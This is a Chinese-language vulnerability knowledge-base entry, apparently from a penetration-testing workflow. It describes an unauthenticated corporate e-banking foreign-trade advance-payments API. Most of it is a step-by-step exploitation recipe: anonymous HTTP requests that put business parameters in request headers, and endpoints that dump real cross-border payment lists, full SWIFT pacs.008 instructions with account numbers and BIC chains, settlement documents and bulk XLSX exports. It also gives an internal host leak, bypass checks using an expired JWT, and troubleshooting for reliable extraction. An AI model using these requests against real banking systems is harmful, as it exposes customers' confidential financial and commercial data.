# OBE COMEX 预付款 BFF 完全缺失鉴权：匿名导出跨境支付操作、SWIFT pacs.008 与清算单据

目标形态：`https://<OBE_HOST>/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/`

> 定位：这是 OBE 企业网银「外贸 COMEX / 预付款（pagos anticipados）」模块自己的 .NET BFF。
> 与同 host 的 `financiacion/bandeja-cheques-echeq`、`acuerdo`、`obi/*` 是**不同模块、不同 BFF 命名空间**，鉴权缺陷同源但端点与数据面不同。
> JWT exp 不校验的通用结论见 kb `obe-module-bff-jwt-exp-not-validated-demo-token`；本条只记录 COMEX 模块的完整武器化入口。

## 1. 前置条件

1. OBE 企业端公网可达（`/obe/` 路径存在），零账号、零 Cookie、零 Token、零 Authorization。
2. 网络直连：`curl --noproxy '*'` 或 `python requests.Session().trust_env=False`。
   **挂代理时会拿到代理页，造出假 200 / 假 404，是本类目标最常见的误判来源。**
3. 限速 ≥2.5s/请求，只做 GET，不构造任何写请求。

## 2. 拿 BFF 基址（匿名 settings.json）

```http
GET /obe/modulos/comercio-exterior/assets/settings.json HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200 application/json  (~457 B)
{
  "bffBaseUrl": "https://<OBE_HOST>/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/",
  "eComexWeb": "http://<INTERNAL_HOST>:9083",
  "...": "其余前端运行期配置"
}
```

- `bffBaseUrl` 给出真实 API 前缀（SPA 的 assets 与 api 目录名不同，不读 settings.json 容易猜错路径而误判 404）；
- `eComexWeb` 回吐内网主机名+端口（COMEX 老系统），可作内网测绘线索。

## 3. ★核心坑：业务参数走 HTTP 请求头，不走 query★

该 BFF 由前端把业务参数 `append` 进 `HttpHeaders` 再请求，用 `?state=2` 这类 query 传参**不生效（返回空/异常）**。
正确姿势是把参数塞进同名请求头：

| 参数 | 头名 | 取值示例 |
|---|---|---|
| 操作状态 | `state` | `1`=Vigentes，`2`=Históricas |
| 操作号 | `operation-number` | `470373` |
| 操作类型 | `operation-acronym` | `TTE` / `TRE` |
| 分支 | `operation-branch` | `0100` |
| 序号 | `operation-sequence` | `0` |
| SWIFT 引用 | `mur` | `3252430159/2` |
| 操作 id | `id-operation` | `470373` |

## 4. 端点矩阵（全部匿名实测 200）

### 4.1 操作列表（数据面总入口）

```http
GET /obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/operations HTTP/1.1
Host: <OBE_HOST>
state: 2
Accept: application/json

HTTP/1.1 200  23,897 B
[ { "ReferenciaOperacion": "TTE-<BRANCH>-<NUM>-0-1", "Importe": "24,936.00", ... } , ... 52 条 ]
```

`state: 1` → 12 条 Vigentes；`state: 2` → 52 条 Históricas；合计 64 笔真实跨境支付操作。
样例：前 6 笔合计 146,158.28 USD。字段含操作类型（TTE/TRE）、受益人、币种、金额、状态。

### 4.2 单笔支付的 SWIFT 报文引用

```http
GET .../api/v1.0/operations/swift-message HTTP/1.1
Host: <OBE_HOST>
operation-number: 470373
operation-acronym: TTE
operation-branch: 0100
operation-sequence: 0

HTTP/1.1 200
[{"MUR":"3252430159/2","Mensaje":"pacs.008","Situacion":"Enviado"}]
```

### 4.3 完整 SWIFT 指令（pacs.008.001.08）

```http
GET .../api/v1.0/operations/swift-detail HTTP/1.1
Host: <OBE_HOST>
mur: 3252430159/2

HTTP/1.1 200  6,784 B
<messages>
  <DbtrAcct><Id><Othr><Id>100-0055***-001</Id></Othr></Id></DbtrAcct>
  <CdtrAcct><Id><Othr><Id>0000041*****</Id></Othr></Id></CdtrAcct>
  <IntrBkSttlmAmt Ccy="USD">...</IntrBkSttlmAmt>
  <!-- 代理行链：BSUPARBAXXX → SCBLUS33XXX → BSCHUYMM -->
  <UETR>d1732b73-****-****-****-************</UETR>
  <!-- SWIFTNet ACK 原文 -->
</messages>
```

泄露内容：汇款人账号、受益人账号、代理行 BIC 链、UETR、金额、ACK 回执——即完整可复用的跨境支付指令。

### 4.4 清算单据下载

```http
GET .../api/v1.0/operations/settlement-detail?identification=1105336 HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200  69,982 B
Content-Type: application/rtf
Content-Disposition: attachment; filename=pagos-anticipados.rtf
```

注意该端点用 **query**（`identification`），与第 3 节的 header 风格混用，实测两者并存。

### 4.5 XLSX 全量导出

```http
GET .../api/v1.0/advance-payments/export-to-excel HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200  23,767 B  application/vnd.openxmlformats-officedocument.spreadsheetml.sheet
```

另有 3 个功能族同形导出端点（实测可下载）。导入 Excel 即全量业务表。

### 4.6 交易链接（拿不到会话，阴性）

```http
GET .../api/v1.0/operations/url-transactional HTTP/1.1
Host: <OBE_HOST>
id-operation: 470373

HTTP/1.1 200
{"url":".../eComexWEB/solicitudLiquidacionOperacion.action?token=<TOKEN>&operacion=470373"}
```

直接访问该 URL → **500**；对 eComexWEB 合成登录未生成会话。结论：可拿到一次性 token 链接，但**未打通交易面控制权**，不要据此声称可发起支付。

### 4.7 其他已实测只读端点

```http
GET .../api/v1.0/advance-payments      → 200 约 15.6KB，38 条记录 / 17 个不同受益人
GET .../api/v1.0/operations/states     → 200 {"Vigentes":1,"Históricas":2}
GET .../api/v1.0/permissions/enterprise→ 200 {"verificado":true,"mensaje":"NORMAL"}
```

`permissions/enterprise` 返回 `verificado:true` 很关键：**服务端自认企业身份校验通过**，而调用方一个凭据都没带——模块用服务端默认上下文替代了真实会话。

## 5. 证否对照（必须做）

**(a) 排除软 404 / catch-all**

```http
GET .../api/v1.0/zz-rand-25912
HTTP/1.1 404  0 B
```

随机路径 404/0B，而业务端点 200 + 数 KB JSON → 200 是真端点，不是 SPA index 回退。

**(b) 证明不校验 JWT 有效性（exp）**

从同模块公开 bundle 取演示 JWT（早已 `exp=2024-02-20`）打 `operations/states`：

```http
HTTP/1.1 500
{"detalle":"System.NullReferenceException: ..."}
```

返回 500 空引用而非 401：请求穿过鉴权层进业务代码，只是演示令牌上下文在库里查不到。**鉴权层不看 exp，也不看主体是否存在。**

**(c) 无头 vs 有头对照**：同一端点带/不带 `Authorization`，业务数据一致 → 对匿名与"持任意令牌"一视同仁。

## 6. 判据（满足 2 条以上即成立）

1. `GET .../operations` 带 `state: 2` 无凭据 200，数组含 TTE/TRE + 金额 + 受益人；
2. `GET .../advance-payments` 无凭据 200，记录数 > 个位数且受益人互不相同（排除演示数据）；
3. `.../operations/states` 与 `.../permissions/enterprise` 无凭据 200（后者 `verificado:true`）；
4. `.../operations/swift-detail` 带 `mur` 头返回 pacs.008 全文；
5. 随机路径 404/0B（排除 catch-all）；
6. 带过期演示 JWT 返回 500 业务异常而非 401。

## 7. 失败时的常见原因

- **参数写成 query**：`?state=2` 不生效，必须用 `state:` 头。这是最容易误判"接口无数据/已修"的点。
- **没读 settings.json 直接猜路径**：漏掉 `api/` 或模块名写成 `comercio-exterior` → 404。
- **走代理**：`--noproxy '*'` 缺失时拿到代理页 200 或 403，正负控全失真。
- **把 500 NullReferenceException 当成"有鉴权/打不动"**：恰恰是穿透鉴权的证据。
- **把 KB 级响应当静态资源**：`advance-payments` 是 `application/json`，用 `jq length` 一眼定性。
- **请求过密**：OBE 侧有 WAF/限速，保持 ≥2.5s。

## 8. 影响与边界

- 影响：匿名获取 **64 笔真实跨境支付操作**、每笔的完整 **SWIFT pacs.008.001.08 指令**（双方账号、代理行 BIC 链、UETR、ACK）、**RTF 清算单据**与 **XLSX 全量导出**；累计可拼出客户的对外贸易流、交易对手与资金路径，属金融机密与商业机密双重泄露。
- `eComexWeb=http://<INTERNAL_HOST>:9083` 泄露内网主机名与端口。
- 边界：本条全程只读 GET，未对真实客户发起写操作；`url-transactional` 的 token 链接访问 500，eComexWEB 合成登录未建会话——**未取得交易面控制权**，不可夸大。
- 降级条件：无凭据访问返回 401/403，或随机路径也返回相同 200（catch-all），或 `permissions/enterprise` 不再 `verificado:true` → 降级。